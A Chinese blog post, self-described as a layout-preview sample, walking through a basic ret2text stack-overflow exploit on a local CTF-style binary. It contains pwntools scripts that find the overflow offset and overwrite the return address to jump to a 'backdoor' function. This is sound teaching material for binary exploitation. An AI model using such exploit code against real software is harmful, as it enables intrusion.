---
title: "示例 · 栈溢出到 ret2text"
date: 2026-12-10
description: "一篇用来预览排版的示例文章：从查保护到写出 exploit，结构按正式文章来，看完就可以删。"
categories: ["Pwn"]
tags: ["栈溢出", "ret2text", "pwntools"]
series: ["How2pwn"]
---

> 这是示例文章，只用来预览排版和代码块效果。确认样式没问题后，直接删掉 `content/binary-security/pwn/example-ret2text/` 整个目录即可。

## 查保护

先确认程序的编译选项，它决定了能走哪条利用链。

```bash
$ checksec --file=./chall
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

没有 canary、没有 PIE、开了 NX——最标准的一道 ret2text。

## 定位溢出点

用 `cyclic` 生成模式串，崩了之后看返回地址被覆盖成什么：

```python
from pwn import *

io = process("./chall")
io.sendline(cyclic(200))
io.wait()
core = io.corefile
offset = cyclic_find(core.rip)
print(f"offset = {offset}")
```

得到的偏移量就是 padding 长度。

## 写 exploit

```python
from pwn import *

elf = ELF("./chall")
io = process("./chall")

payload  = b"A" * 40
payload += p64(elf.symbols["backdoor"])

io.sendline(payload)
io.interactive()
```

| 步骤 | 目的 | 关键输出 |
| --- | --- | --- |
| checksec | 确认保护 | NX / No PIE |
| cyclic | 求偏移 | offset = 40 |
| p64 | 覆写返回地址 | 跳转 backdoor |

## 结论

ret2text 的难点不在 payload，而在**确认偏移量**和**确认目标地址**这两步。把这两步写成脚本，后面换成 ret2libc、ret2dlresolve 时只是替换最后一段。
